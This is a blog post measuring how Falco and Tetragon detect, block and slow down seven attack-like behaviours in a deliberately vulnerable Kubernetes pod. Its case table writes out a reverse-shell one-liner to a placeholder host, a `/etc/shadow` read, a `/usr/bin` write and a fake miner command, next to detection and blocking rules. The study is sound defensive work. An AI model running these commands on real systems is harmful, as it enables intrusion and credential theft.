---
title: 'Falco vs Tetragon: What Your Containers Do at Runtime, Measured'
excerpt: 'Seven attack-like behaviours against a deliberately vulnerable pod, under Falco and under Tetragon. Falco caught four with no custom rules; Tetragon caught all seven once we wrote policies, and it blocked what we tested, but a SIGKILL still let the TCP handshake reach the attacker. Detection, time to alert, overhead and enforcement, measured.'
category:
  name: 'Kubernetes'
  slug: 'kubernetes'
date: '2026-12-03'
publishedAt: '2026-12-03T15:00:00Z'
updatedAt: '2026-12-03T15:00:00Z'
readingTime: '24 min read'
author:
  name: 'DevOps Daily Team'
  slug: 'devops-daily-team'
featured: false
tags:
  - Kubernetes
  - Security
  - Falco
  - Tetragon
  - eBPF
  - Containers
  - Runtime Security
---

We ran seven attack-like behaviours against a deliberately vulnerable pod and watched what Falco and Tetragon saw. Falco 0.45.2 with its default rules caught four of the seven with no custom rules at all: a read of `/etc/shadow`, a reverse shell, a dropped binary posing as a crypto miner and an interactive `kubectl exec` shell. It missed a shell spawned by the web process, a write into `/usr/bin` and a plain outbound connection. Tetragon 1.8.0 has no rules, so out of the box it flagged nothing. With two TracingPolicies and a one-line filter per case, all written by us, it caught all seven. Three custom Falco rules closed Falco's gaps too.

The bigger difference is what each tool can do about it. Falco can only tell you. Tetragon can stop the process inside the kernel, and we tested 13 enforcement policies to see what really gets stopped. A SIGKILL on `tcp_connect` killed the reverse shell every time, yet the TCP handshake still reached our listener in 5 runs out of 5. A SIGKILL on writes into `/usr/bin` killed the shell but left an empty file behind. A policy that overrides `openat()` blocked nothing at all, because the Alpine image's libc calls `open()`.

At a normal 2,000 requests per second both added only tens of microseconds to the mean request. Under load they cost in different places. Falco took a flat 12 to 15% off syscall-heavy work. Tetragon with no policy cost nothing on I/O but 28% on process starts, and one file-access policy on a hook that runs on every read and write took 81% off small reads and writes.

Everything ran on one throwaway DigitalOcean droplet. This is a lab, not production traffic, and the post says where that limits the numbers. The scripts, policies and raw results are public.

```github
https://github.com/The-DevOps-Daily/runtime-security-lab
```

## TL;DR

- **Detection with no custom rules:** Falco's stable rules caught 4 of 7 cases (shadow read, reverse shell, dropped binary, TTY shell) in 10 of 10 runs each. Tetragon raised nothing; its default process events are enough for a filter to spot 3 of 7.
- **Detection with a little work:** three custom Falco rules (23 lines) took Falco to 7 of 7. Two TracingPolicies (33 lines) plus a filter per case took Tetragon to 7 of 7. Falco's incubating and sandbox rulesets reached 6 of 7 but raised 23 to 37 alerts per overhead round on the host's own processes, with no attack running.
- **Time to alert on disk:** Tetragon 0.7 ms median, 3.0 ms worst. Falco 1.5 ms median, but 7 of 40 first alerts took more than 8 ms (up to 24.3 ms).
- **Overhead:** at 2,000 req/s the mean request went from 0.396 ms to 0.428 ms with Falco and 0.469 ms with Tetragon's policies. Flat out, Falco cost 12% of nginx throughput, 12% of process starts and 15% of small syscalls. Tetragon with no policy cost 0%, 28% and 0%. With our file-access policy, Tetragon cost 21%, 30% and 81%.
- **Blocking:** only Tetragon can. `Override` (return an error) stopped every operation it was aimed at, once it hooked the syscall the program really used. `Sigkill` stopped every process, but a TCP handshake to our on-node listener still completed in 20 of 20 runs (two hook points, 10 runs each) and an empty file was left in `/usr/bin`. An `openat()`-only policy blocked nothing on Alpine, whose libc calls `open()`.
- **BPF LSM hooks are the cleaner way to block, but they were off.** Our droplet's Ubuntu 24.04 image had `CONFIG_BPF_LSM=y` but no `bpf` in the active LSM list. After one kernel flag and a reboot, Tetragon's LSM policies refused file opens, connects and execs from `/tmp` in 5 of 5 runs each.

## Prerequisites

- A throwaway Ubuntu 24.04 amd64 host with a root shell. We used a CPU-Optimized droplet with 4 dedicated vCPUs and 8 GB of memory. The victim app runs shell commands on request, so never run it anywhere that matters.
- Nothing else: `scripts/00-bootstrap.sh` installs k3s, Helm, fortio and Docker (Docker only to build the victim image).
- Basic Kubernetes and Linux: pods, DaemonSets, what a syscall is. If eBPF is new to you, the [eBPF network observability quiz](/quizzes/ebpf-network-observability-quiz) covers the basics.

## The lab

Image scanners (see the [Snyk vs Trivy comparison](/comparisons/snyk-vs-trivy)) tell you what could go wrong in an image. Runtime tools tell you what a container is doing right now. To compare two of them we needed a container that misbehaves on cue, the same way every time.

The victim is a small Python web app with a command-injection hole: `GET /run?case=shadow` runs a fixed shell command, the way a vulnerable endpoint would run whatever an attacker sends. It records the wall clock right before it starts the command, so we can measure how long each tool takes to raise the alert. The "attacker" is a listener on the droplet's public IP, which plays a reverse-shell handler on port 4444 and a mining pool on port 3333. It logs every connection and every byte it receives, so for each attack we know whether it worked, not only whether it was flagged.

```diagram
{
  "type": "infra",
  "flow": [
    { "label": "curl /run?case=X", "icon": "globe", "tone": "slate" },
    { "label": "victim pod", "icon": "box", "tone": "red" },
    { "label": "listener :4444 :3333", "icon": "server", "tone": "amber" }
  ],
  "groups": [
    {
      "label": "One droplet, k3s v1.37.2",
      "sub": "4 dedicated vCPU, 8 GB, Ubuntu 24.04, kernel 6.8",
      "icon": "cpu",
      "tone": "blue",
      "nodes": [
        { "label": "victim", "sub": "python app with RCE", "icon": "box", "tone": "red" },
        { "label": "web", "sub": "nginx, 1 CPU, load target", "icon": "globe", "tone": "green" },
        { "label": "Falco or Tetragon", "sub": "DaemonSet, eBPF", "icon": "shield", "tone": "violet" },
        { "label": "listener", "sub": "attacker side, on the host", "icon": "server", "tone": "amber" }
      ]
    }
  ]
}
```

The seven cases:

| Case                       | What runs in the victim pod                                                                                                                                                    |
| -------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Shell from the web process | python spawns `sh -c id`                                                                                                                                                       |
| Read `/etc/shadow`         | `cat /etc/shadow`                                                                                                                                                              |
| Write into `/usr/bin`      | `echo pwned > /usr/bin/rtsec-evil`                                                                                                                                             |
| Outbound connection        | `curl http://1.1.1.1/`                                                                                                                                                         |
| Reverse shell              | `bash -i >& /dev/tcp/NODE_IP/4444 0>&1`; the listener sends one command and gets the output back                                                                               |
| Crypto-miner-like process  | copy a binary to `/tmp/xmrig` and run it with `-o stratum+tcp://NODE_IP:3333`. It sends a Stratum login line and keeps one CPU busy for about three seconds. It mines nothing. |
| `kubectl exec` shell       | `kubectl exec -it victim -- sh` with a real TTY, typing `id` and `exit`                                                                                                        |

Each case ran 10 times per configuration, 3 seconds apart. In the run with no tool installed, every attack worked 10 times out of 10: the shadow file came back, the file landed in `/usr/bin`, the listener got the reverse shell's output and the miner's login line. That matters, because a missed detection is only a miss if the attack really happened.

A few details that shape the numbers:

- **The "outbound" address is the node's own public IP** for the reverse shell and the miner. The packets never leave the host, but at the syscall and `tcp_connect` level, where both tools look, it is a connection to a public, non-cluster address. The plain outbound case goes to `1.1.1.1` for real.
- **The "miner" binary is copied into `/tmp`, not downloaded.** For the kernel it is the same thing: a new executable in the container's writable layer.
- **Time to alert is time to disk.** A small tailer reads each tool's JSON output file and stamps every line with the wall clock when it first reads it. It polls the file every 1 ms, and we did not calibrate its own delay. That is the earliest point a log shipper could pick the alert up. Falcosidekick, a SIEM or a pager adds its own delay after that, and we did not measure any of those.

## The two tools in one paragraph each

**Falco** is a CNCF graduated project. Its driver (the modern eBPF probe by default) collects syscalls, and a userspace engine matches them against a ruleset. The default install loads the stable rules (`falco-rules:5`). Falco also ships incubating and sandbox rulesets that are off by default because they are noisier or less mature. Falco detects; it does not block. Its sister project Falco Talon can respond to alerts, for example by deleting a pod, which is a reaction after the fact, and we did not test it.

**Tetragon** is a Cilium sub-project (the [Cilium vs Calico comparison](/comparisons/cilium-vs-calico) covers Cilium itself). With no configuration it reports every process start and exit, with Kubernetes pod metadata. Everything else comes from **TracingPolicies**: you name a kernel function (a kprobe, tracepoint or LSM hook), filter its arguments in the kernel, and choose an action. The action can be `Post` (emit an event), `Sigkill` (kill the process) or `Override` (make the function return an error instead of running). There is no ruleset; what you detect is what you write.

Versions, all current stable releases on 2026-11-28:

| Component | Version                                                                            | Notes                                                                 |
| --------- | ---------------------------------------------------------------------------------- | --------------------------------------------------------------------- |
| Falco     | [0.45.2](https://github.com/falcosecurity/falco/releases/tag/0.45.2) (chart 9.2.2) | modern eBPF driver; we only added JSON file output and 15 s metrics   |
| Tetragon  | [v1.8.0](https://github.com/cilium/tetragon/releases/tag/v1.8.0) (chart 1.8.0)     | chart defaults; export file allowed to reach 2 GB so it never rotates |
| k3s       | v1.37.2+k3s1                                                                       | single node                                                           |
| Kernel    | 6.8.0-149-generic                                                                  | Ubuntu 24.04 droplet image                                            |

Falco 0.45.0 changed how rule conditions read string fields ([release notes](https://github.com/falcosecurity/falco/releases/tag/0.45.0)), and 0.45.2 is a small follow-up that refreshed CA trust stores and bundled OpenSSL. Tetragon 1.8.0 is a large release (566 pull requests by its own count) that adds stateful tracing policies and command-line argument selectors, and removes some deprecated actions. Nothing we used depends on the new features.

## What each tool caught

The two tools need different definitions, so here they are. For Falco, a case counts as caught when one of its rules fires for the victim pod during the case: from the moment the app starts the command until 1.5 seconds after it returns. That is generous: a rule that fires on something related to the attack (such as `curl` starting) counts, even if it says nothing about the operation itself. For Tetragon, which has no rules, a case counts as caught when an event in the same window matches a case-specific filter in `analysis/summarize.py`: a hit on one of our two policies, or a process start that a one-line filter would flag. That is strict on what matches but lenient on effort, because we wrote the filters knowing the cases.

| Case (10 runs each)        | Falco, stable rules | Falco + incubating and sandbox  | Falco + 3 custom rules    | Tetragon, no policy | Tetragon + 2 policies                     |
| -------------------------- | ------------------- | ------------------------------- | ------------------------- | ------------------- | ----------------------------------------- |
| Shell from the web process | 0                   | 0                               | 10                        | 10                  | 10                                        |
| Read `/etc/shadow`         | 10                  | 10                              | 10                        | 0                   | 10                                        |
| Write into `/usr/bin`      | 0                   | 10                              | 10                        | 0                   | 10                                        |
| Outbound connection        | 0                   | 10                              | 10                        | 0                   | 10                                        |
| Reverse shell              | 10                  | 10                              | 10                        | 0                   | 10                                        |
| Crypto-miner-like process  | 10                  | 10                              | 10                        | 10                  | 10                                        |
| `kubectl exec` shell       | 10                  | 10                              | 10                        | 10                  | 10                                        |
| **Cases caught**           | **4 of 7**          | **6 of 7**                      | **7 of 7**                | **3 of 7**          | **7 of 7**                                |
| Configuration we wrote     | none                | none (two rulesets switched on) | 3 rules, 23 lines of YAML | 3 filters           | 2 policies (33 lines of YAML) + 7 filters |

Every case was either caught in all 10 runs or in none; nothing was flaky. For Tetragon "no policy" the number is what a filter over the default process events can see, not alerts the tool raised.

**Falco's default rules caught the noisy, well-known patterns.** The `/etc/shadow` read, the reverse shell (Falco saw `bash` duplicate a network socket onto its stdin and stdout), the dropped binary and the TTY shell were all caught 10 times out of 10 with zero configuration. Here is the shadow alert as it landed on disk, trimmed:

```text
Warning Sensitive file opened for reading by non-trusted program | file=/etc/shadow
gparent=containerd-shim evt_type=open user=root process=cat proc_exepath=/bin/busybox
parent=python3 command=cat /etc/shadow terminal=0 container_name=app
container_image_repository=docker.io/library/rtsec-victim k8s_pod_name=victim k8s_ns_name=lab
```

**The three misses are the quiet ones.** A web process running `sh -c id` is what a command-injection bug looks like, and no stable rule fired on it in 10 runs. A write into `/usr/bin` and a `curl` to the internet are not covered by the stable rules either. Falco's incubating and sandbox rulesets catch two of the three (`Write below binary dir`, and `Launch Ingress Remote File Copy Tools in Container`, which fires because `curl` ran, not because of where it connected). The shell from the web process was still missed. The extra rules also cost something when nothing was happening: over each overhead round, from install to the end, with no attacks at all, they raised 23 to 37 alerts (`Write below root` and `Unexpected UDP Traffic`) on the host's own processes. The stable rules raised none.

**Three custom Falco rules closed the gaps.** We wrote one rule per miss, seven to nine lines of YAML each, and loaded them next to the stable rules. With them Falco caught all seven:

```yaml
- rule: Shell spawned by an application in a container
  desc: A shell whose parent is neither a shell nor the container runtime.
  condition: >
    spawned_process and container and proc.name in (shell_binaries)
    and not proc.pname in (shell_binaries) and not container_entrypoint
  output: Shell spawned by an application (parent=%proc.pname cmdline=%proc.cmdline pod=%k8s.pod.name)
  priority: WARNING
```

One catch with that rule: every case we trigger over HTTP starts with python running `sh`, because that is how the injection works, so the rule fired in all six of those case windows. After seeing that, we counted it as a detection for the shell case only. It did not change any count, because every other case also had its own specific rule fire.

**Tetragon out of the box is a process log, not a detector.** With no policy it reports every process start and exit with its pod, binary, arguments and parent. That is enough for a filter to spot three of the seven cases: the shell with a python parent, the binary run from `/tmp`, and the shell whose parent is `runc` or `containerd-shim` (a `kubectl exec`). It cannot see file access or network connections at all until you add policies.

**With two policies, Tetragon saw all seven.** One hooks `security_file_permission` and reports reads of `/etc/shadow` and writes into binary directories. The other hooks `tcp_connect` and reports connections outside private ranges:

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: detect-outbound-connect
spec:
  kprobes:
    - call: tcp_connect
      syscall: false
      args:
        - { index: 0, type: sock }
      selectors:
        - matchArgs:
            - index: 0
              operator: NotDAddr
              values: ['127.0.0.0/8', '10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16']
```

The events are detailed (process, parent, pod, function, arguments, the matched policy), but they are events, not alerts. There is no rule name, no priority and no sentence for a human. Turning them into a page is your job, in your SIEM or in a small consumer of Tetragon's export. And there are a lot of them: for the 70 attack runs, Tetragon exported 380 events from the victim pod, against 60 Falco alerts. In the overhead rounds, where nothing attacked anything, it exported about 21.7 MB of JSON per round, almost all of it one start and one exit event for each of the 5,000 processes in the exec test. In the second session's four Tetragon rounds, where we logged event types, no policy event appeared in the export. That is not the same scope as Falco's host alerts above: Tetragon's default export drops events from the host and from `kube-system`, so host processes could not have shown up there at all.

## How fast the alert lands

Both tools get an alert onto the node's disk in milliseconds. We measured two intervals for every detected run: from the kernel event (the timestamp inside the alert) to the moment the line appeared in the output file, and from the moment the app started the command to that same moment.

```chart
{
  "type": "cdf",
  "title": "Kernel event to alert on the node's disk",
  "unit": "ms",
  "caption": "First alert of each detected attack run. Falco 0.45.2 stable rules (40 runs), Tetragon 1.8.0 with our 2 policies (70 runs). Measured by a reader that polls the JSON output file every 1 ms; its own delay is included and not calibrated. Lab droplet, 4 vCPU.",
  "series": [
    {
      "name": "Falco",
      "samples": [0.51, 0.57, 0.74, 0.76, 0.77, 0.78, 0.8, 0.81, 0.83, 0.88, 0.89, 0.91, 0.98, 0.99, 1.04, 1.15, 1.15, 1.2, 1.35, 1.41, 1.63, 1.78, 1.79, 1.88, 1.93, 1.94, 1.95, 2.18, 2.44, 3.01, 3.13, 4.49, 5.96, 8.83, 9.59, 12.58, 20.95, 21.04, 21.23, 24.35],
      "color": "#00aec7"
    },
    {
      "name": "Tetragon",
      "samples": [0.21, 0.26, 0.32, 0.34, 0.37, 0.38, 0.39, 0.4, 0.42, 0.42, 0.44, 0.45, 0.46, 0.46, 0.47, 0.47, 0.52, 0.52, 0.52, 0.53, 0.54, 0.55, 0.56, 0.59, 0.6, 0.6, 0.62, 0.63, 0.63, 0.63, 0.66, 0.67, 0.69, 0.69, 0.72, 0.73, 0.76, 0.83, 0.84, 0.87, 0.88, 0.88, 0.88, 0.89, 0.91, 0.94, 0.97, 0.97, 0.97, 0.98, 1.0, 1.02, 1.05, 1.06, 1.06, 1.09, 1.11, 1.17, 1.2, 1.23, 1.26, 1.31, 1.31, 1.33, 1.34, 1.38, 1.4, 1.41, 2.12, 2.98],
      "color": "#f59e0b"
    }
  ]
}
```

| First alert per run                               | Falco, stable rules | Falco + 3 custom rules | Tetragon + 2 policies |
| ------------------------------------------------- | ------------------- | ---------------------- | --------------------- |
| Kernel event to disk, median                      | 1.5 ms              | 3.7 ms                 | 0.7 ms                |
| Kernel event to disk, p95                         | 21.0 ms             | 18.6 ms                | 1.4 ms                |
| Kernel event to disk, max                         | 24.3 ms             | 20.7 ms                | 3.0 ms                |
| Command start to disk, `/etc/shadow` case, median | 2.3 ms              | 5.8 ms                 | 1.8 ms                |

Tetragon was faster and much steadier: every one of its 380 events in the detection runs reached the file within 3.6 ms. Falco's median was close, but 7 of its 40 first alerts took more than 8 ms (8.8 to 24.3 ms) with the stable rules. The configurations with more rules had more slow alerts (24 of 70 with our custom rules, 28 of 60 with the incubating and sandbox rules), but they also had different alerts and case mixes, so we cannot say the rules caused it. We did not dig into where in Falco's output path that time goes. Keep in mind these are two different measurements of a sort: each tool stamps its own event at its own hook, and our filters for Tetragon ran afterwards, outside the timing.

For an interactive `kubectl exec`, the median from command start to alert was 131 to 138 ms for both tools, but that is `kubectl` setting up the session: the event to disk part was 0.7 to 1.4 ms.

None of these numbers matter much to a human reading alerts. They matter if you plan to react to alerts automatically: an alert that takes 20 ms to arrive describes an event that is already 20 ms old, and the process may have finished by then: one reverse shell in our runs completed in under 5 ms. Tetragon's enforcement does not wait for any alert, which is the next section.

## What it costs

Both tools run their kernel side as eBPF programs that execute in the context of the process making the syscall. That cost lands on your workload, not on the agent's own CPU line in `top`, so we measured the workloads, not only the agents.

Every configuration ran three rounds, in a rotated order, on the same droplet. Each round had five phases: 60 seconds idle, nginx at a fixed 2,000 requests per second, nginx flat out for 30 seconds, 5,000 `fork` and `exec` calls of `/bin/true`, and 2,000,000 one-byte `dd` reads and writes. The nginx pod and the bench pod were each capped at one CPU, so anything the kernel hooks add shows up as lower throughput. The three rounds agreed closely: the widest spread between the best and worst round on any throughput number was 3.7% of the median, far smaller than the differences below.

```chart
{
  "type": "bar",
  "title": "Throughput with each agent, as % of no agent",
  "unit": "%",
  "caption": "Median of 3 rounds, 4 vCPU CPU-Optimized droplet, kernel 6.8. nginx: req/s with 32 connections, nginx capped at 1 CPU. exec: fork+exec of /bin/true per second. syscalls: 1-byte dd read+write pairs per second. Higher is better. Raw data: results/overhead/ in the repo.",
  "rows": [
    {
      "label": "nginx req/s",
      "value": 88.1,
      "series": "Falco"
    },
    {
      "label": "nginx req/s",
      "value": 99.9,
      "series": "Tetragon, no policy"
    },
    {
      "label": "nginx req/s",
      "value": 78.5,
      "series": "Tetragon + 2 policies"
    },
    {
      "label": "exec/s",
      "value": 87.6,
      "series": "Falco"
    },
    {
      "label": "exec/s",
      "value": 72.4,
      "series": "Tetragon, no policy"
    },
    {
      "label": "exec/s",
      "value": 69.6,
      "series": "Tetragon + 2 policies"
    },
    {
      "label": "syscalls/s",
      "value": 84.7,
      "series": "Falco"
    },
    {
      "label": "syscalls/s",
      "value": 99.5,
      "series": "Tetragon, no policy"
    },
    {
      "label": "syscalls/s",
      "value": 18.7,
      "series": "Tetragon + 2 policies"
    }
  ],
  "series": [
    {
      "name": "Falco",
      "color": "#00aec7"
    },
    {
      "name": "Tetragon, no policy",
      "color": "#a3a3a3"
    },
    {
      "name": "Tetragon + 2 policies",
      "color": "#f59e0b"
    }
  ],
  "refs": [
    {
      "value": 100,
      "label": "no agent"
    }
  ]
}
```

| Median of 3 rounds                 | No agent   | Falco (stable rules) | Falco (all rules)  | Tetragon, no policy | Tetragon + 2 policies |
| ---------------------------------- | ---------- | -------------------- | ------------------ | ------------------- | --------------------- |
| Mean request time at 2,000 req/s   | 0.396 ms   | 0.428 ms             | 0.425 ms           | 0.398 ms            | 0.469 ms              |
| Requests over 1 ms at 2,000 req/s  | 0.35%      | 0.65%                | 0.72%              | 0.33%               | 0.99%                 |
| Host CPU busy at 2,000 req/s       | 0.35 cores | 0.41                 | 0.43               | 0.36                | 0.45                  |
| nginx max req/s (1 CPU)            | 18,209     | 16,038 (-11.9%)      | 15,888 (-12.7%)    | 18,182 (-0.1%)      | 14,302 (-21.5%)       |
| fork+exec per second               | 2,342      | 2,050 (-12.4%)       | 2,054 (-12.3%)     | 1,696 (-27.6%)      | 1,630 (-30.4%)        |
| 1-byte read+write pairs per second | 1,507,000  | 1,276,000 (-15.3%)   | 1,284,000 (-14.8%) | 1,500,000 (-0.5%)   | 282,000 (-81.3%)      |
| Agent CPU during the exec storm    | -          | 0.10 cores           | 0.15               | 0.63                | 0.61                  |
| Agent memory, main process (RSS)   | -          | 102 MiB              | 107 MiB            | 159 MiB             | 199 MiB               |
| Agent memory, all agent processes  | -          | 180 MiB              | 186 MiB            | 212 MiB             | 252 MiB               |

Four things stand out.

**At a normal request rate, the latency cost is tens of microseconds.** At 2,000 requests per second the mean request took 0.396 ms with no agent, 0.428 ms with Falco and 0.469 ms with Tetragon and its two policies; Tetragon with no policy was at 0.398 ms. The share of requests slower than 1 ms went from 0.35% to 0.65% with Falco and to about 1% with Tetragon's policies. Host CPU rose by about 0.06 cores for Falco and 0.10 for Tetragon with policies, on a box doing 0.35 cores of real work. (We report the mean because fortio's latency histogram had 1 ms buckets in this setup, too coarse for a meaningful p50 or p99 below 1 ms.)

**Falco costs a flat 12 to 15% on syscall-heavy work.** Falco's driver attaches to the kernel's generic syscall entry and exit tracepoints, so every syscall runs a little eBPF code, even the ones Falco then drops. And it does ignore most of them: by default Falco only collects the syscalls its loaded rules need, and `read` and `write` are not among them (see `base_syscalls` in [falco.yaml](https://github.com/falcosecurity/falco/blob/master/falco.yaml)). That is why its agent used only 0.01 cores during the `dd` run while `dd` still lost 15%. Loading the incubating and sandbox rules barely changed the throughput numbers, but doubled the agent's CPU at full nginx load (0.13 to 0.25 cores) and added host alerts we never asked for (below).

**Tetragon with no policy costs almost nothing, except on process starts.** Without a TracingPolicy, Tetragon only watches process lifecycle, so nginx and `dd` ran at full speed. Process starts are where it works: 28% fewer `exec` calls per second, 0.63 cores of agent CPU to build and export the events, and 21.6 to 21.8 MB of exported JSON per round, almost all of it those 5,000 processes.

**One file-access policy cost Tetragon 81% on small reads and writes.** Our `detect-file-access` policy hooks `security_file_permission`, which the kernel calls on every `read` and every `write`, sockets included. The path filter runs in the kernel, but it runs on every call. That took 1-byte I/O from 1.5 million pairs per second to 282,000, and nginx's ceiling from 18,182 requests per second (Tetragon with no policy) to 14,302. To check that the policy and not something else was the cost, a second session ran Tetragon with only the `tcp_connect` policy. nginx and `dd` were back within 1% of no agent (18,253 req/s and 1,493,000 pairs per second, against 18,266 and 1,505,000 in that session), while both policies together cost 21% and 81% again. `tcp_connect` runs once per connection; `security_file_permission` runs on every read and write.

The agents themselves stayed small and steady: Falco's main process peaked at about 102 MiB of RSS and Tetragon's at 159 to 199 MiB (RSS does not include the kernel memory BPF maps use). Every Falco metrics snapshot showed zero dropped events; they came every 15 seconds, and the last one in each round fell in the full-load nginx phase, so the short exec and `dd` phases after it are not covered.

## What Tetragon can block, and what still gets through

Falco stops at the alert. Tetragon can act in the kernel, in the context of the process that made the call, before control returns to it. We applied ten enforcement policies, one at a time, each scoped to the victim pod with a `podSelector`, and ran the cases each one targets 5 times. For every run we recorded the exit code, whether any output leaked, what file was left behind and what reached the attacker's listener.

| Policy                 | Hook, action                            | Case                                      | Result in 5 of 5 runs                 | What still got through                                 |
| ---------------------- | --------------------------------------- | ----------------------------------------- | ------------------------------------- | ------------------------------------------------------ |
| `kill-shadow-read`     | `security_file_permission`, Sigkill     | Read `/etc/shadow`                        | `cat` killed                          | nothing, 0 bytes of output                             |
| `kill-binwrite`        | `security_file_permission`, Sigkill     | Write into `/usr/bin`                     | shell killed                          | **an empty `/usr/bin/rtsec-evil`**                     |
| `override-openat`      | `sys_openat`, Override                  | Read `/etc/shadow`, write into `/usr/bin` | **not blocked**                       | **everything**: musl calls `open()`                    |
| `override-open`        | `sys_open` + `sys_openat`, Override     | Read `/etc/shadow`, write into `/usr/bin` | `EPERM`                               | nothing, no file                                       |
| `kill-connect`         | `tcp_connect`, Sigkill                  | Reverse shell, miner                      | process killed                        | **a completed TCP handshake** to the listener, 0 bytes |
| `kill-connect-syscall` | `sys_connect`, Sigkill                  | Reverse shell, miner                      | process killed                        | **a completed TCP handshake** to the listener, 0 bytes |
| `override-connect`     | `sys_connect`, Override                 | Reverse shell, miner                      | `EPERM`                               | nothing, no connection                                 |
| `kill-exec-tmp`        | `security_bprm_creds_for_exec`, Sigkill | Miner                                     | killed during `exec`, never connected | the copied binary in `/tmp` (written before the exec)  |
| `override-execve-tmp`  | `sys_execve`, Override                  | Miner                                     | `EPERM`                               | the copied binary in `/tmp`                            |
| `kill-shells`          | `security_bprm_creds_for_exec`, Sigkill | Shell, reverse shell, `kubectl exec`      | killed                                | nothing                                                |

With no policy, the same cases worked every time: the shadow file came back, a 6-byte file landed in `/usr/bin`, the listener received the reverse shell's output (152 bytes) and the miner's login line (83 bytes). The raw records are in `results/enforce/`.

Three results are worth reading slowly.

**SIGKILL stops the process, not always the operation.** Tetragon's [enforcement docs](https://tetragon.io/docs/concepts/enforcement/) say it plainly: a SIGKILL "does not always stop the operation being performed by the process that triggered the operation", and they give `write()` as the example. We saw two versions of that:

- `kill-connect` hooks `tcp_connect`, the kernel function that sends the SYN. The signal is queued, the function keeps running, and the kernel finishes the TCP handshake on its own. The reverse shell and the miner both died before sending a single byte, but our listener accepted the connection 10 times out of 10. `kill-connect-syscall` sends the same SIGKILL one step earlier, on entry to the `connect()` syscall, and the result was the same: 10 handshakes out of 10. Our listener ran on the node itself, so this is the local path. We did not test whether a remote server would see a completed handshake over a real network, but it would at least see the SYN, and so would your egress logs.
- `kill-binwrite` hooks `security_file_permission` with a write mask. The shell died before the write, so no data landed, but the shell had already created `/usr/bin/rtsec-evil` when it opened the file. An empty file was left behind every time.

**A pod-wide "no shells" policy works, with a catch.** `kill-shells` killed the injected shell, the reverse shell and the `kubectl exec` session every time. On Alpine, `/bin/sh` is a symlink to BusyBox, so the policy also lists `/bin/busybox`, which means it kills every BusyBox command in that pod (`cat`, `ls`, `cp`), not only shells. That is fine for a distroless or scratch-based image that should never run any of them, and a broken pod for an image that does.

**Override stops the operation, but only for the call you hooked.** `Override` makes the hooked function return an error instead of running, so the process gets `EPERM` and the call does nothing. For kprobes, that only works on functions the kernel allows errors to be injected into, listed in `/sys/kernel/debug/error_injection/list`. On our 6.8 kernel that list had syscalls such as `__x64_sys_openat`, `__x64_sys_connect` and `__x64_sys_execve`, and no `security_*` function, so our kprobe `Override` policies hook syscalls. Hooking syscalls brings the next problem.

**Our openat() policy blocked nothing.** `override-openat` refused `openat()` on `/etc/shadow` and write-mode opens in binary directories. The victim still read the shadow file and still wrote into `/usr/bin`, 5 times out of 5. The victim image is Alpine, and musl libc calls the older `open()` syscall on x86_64, not `openat()`. Adding `sys_open` to the same policy (`override-open`) blocked both cases every time. A syscall-level policy has to cover every syscall that can do the same thing, and you only find out which ones by testing against the images you really run.

### The LSM version, with one kernel flag

Tetragon can also attach to BPF LSM hooks (`lsmhooks` in a policy), which are the kernel's own security checks: `file_open`, `socket_connect`, `bprm_check_security` and so on. There, `Override` is the normal way to deny, it does not depend on the error-injection list, and it does not care which syscall or libc wrapper got there. The catch: the kernel has to have `bpf` in its active LSM list, and on our Ubuntu 24.04 droplet it did not:

```terminal
{
  "title": "rtsec-1",
  "prompt": "#",
  "steps": [
    { "cmd": "cat /sys/kernel/security/lsm", "output": "lockdown,capability,landlock,yama,apparmor" },
    { "cmd": "grep CONFIG_BPF_LSM /boot/config-$(uname -r)", "output": "CONFIG_BPF_LSM=y" },
    { "comment": "built in, not enabled: add it to the kernel command line and reboot (last line of output shown)" },
    { "cmd": "scripts/70-enable-bpf-lsm.sh", "output": "rebooting; after boot /sys/kernel/security/lsm should end in ,bpf" },
    { "comment": "after the reboot" },
    { "cmd": "cat /sys/kernel/security/lsm", "output": "lockdown,capability,landlock,yama,apparmor,bpf" }
  ]
}
```

After the reboot we ran three LSM policies, 5 times per case:

| Policy         | LSM hook                  | Case                  | Result in 5 of 5 runs | What still got through             |
| -------------- | ------------------------- | --------------------- | --------------------- | ---------------------------------- |
| `lsm-file`     | `file_open`               | Read `/etc/shadow`    | `EPERM`               | nothing                            |
| `lsm-file`     | `file_permission` (write) | Write into `/usr/bin` | `EPERM` on the write  | **an empty `/usr/bin/rtsec-evil`** |
| `lsm-connect`  | `socket_connect`          | Reverse shell, miner  | `EPERM`               | nothing, no connection             |
| `lsm-exec-tmp` | `bprm_check_security`     | Miner                 | `EPERM`               | the copied binary in `/tmp`        |

`socket_connect` and `bprm_check_security` did what the syscall `Override` policies did, without having to list `connect` or every `exec` variant. The write case left the same empty file as `kill-binwrite`, because the shell creates the file when it opens it and our hook only refused the write. Refusing the creation needs a hook on file creation, which we did not write. If you cannot change your nodes' kernel command line, as is common with managed node pools, check `/sys/kernel/security/lsm` on your nodes before you plan on LSM policies.

## What we could not conclude

- **One node, one kernel, one image.** Everything ran on a single k3s node with kernel 6.8 and an Alpine-based victim. The `openat()` result in particular depends on the libc: glibc's `open()` uses the `openat` syscall, so the openat-only policy would probably have worked on a glibc image. We did not test one.
- **Our Tetragon detections were written for our attacks.** Falco's stable rules were written by other people, with no knowledge of this test. Our two Tetragon policies and seven filters were written by us, knowing the seven cases. Seven out of seven for Tetragon says the events carry enough information; it does not say Tetragon would catch an attack nobody wrote a policy for. The fair comparison is Falco with three custom rules, which also reached seven out of seven.
- **No evasion.** Every attack was the plain, textbook version. A real attacker renames binaries, uses relative paths, symlinks, `memfd_create`, other syscalls, or a static binary that never calls a shell. Both tools have answers to some of that and not to all of it, and we tested none of it.
- **Alert delivery stops at the node's disk.** We did not run Falcosidekick, Tetragon's gRPC export, a log shipper or a SIEM. Those add their own delay and their own failure modes.
- **Overhead covers these configurations only.** We measured Falco with its stable and with all rulesets, not with our three custom rules (one of which watches `connect` and could change Falco's syscall set), and we measured no enforcement policy under load. The plain outbound case was not part of the enforcement tests.
- **No Kubernetes audit log.** Falco can also read the Kubernetes audit log with its `k8saudit` plugin, which would see the `kubectl exec` API call itself. We only tested the syscall source.
- **Falco Talon not tested.** Falco's response engine reacts to alerts (for example by deleting the pod). That is a different thing from Tetragon's in-kernel action and would need its own measurement.
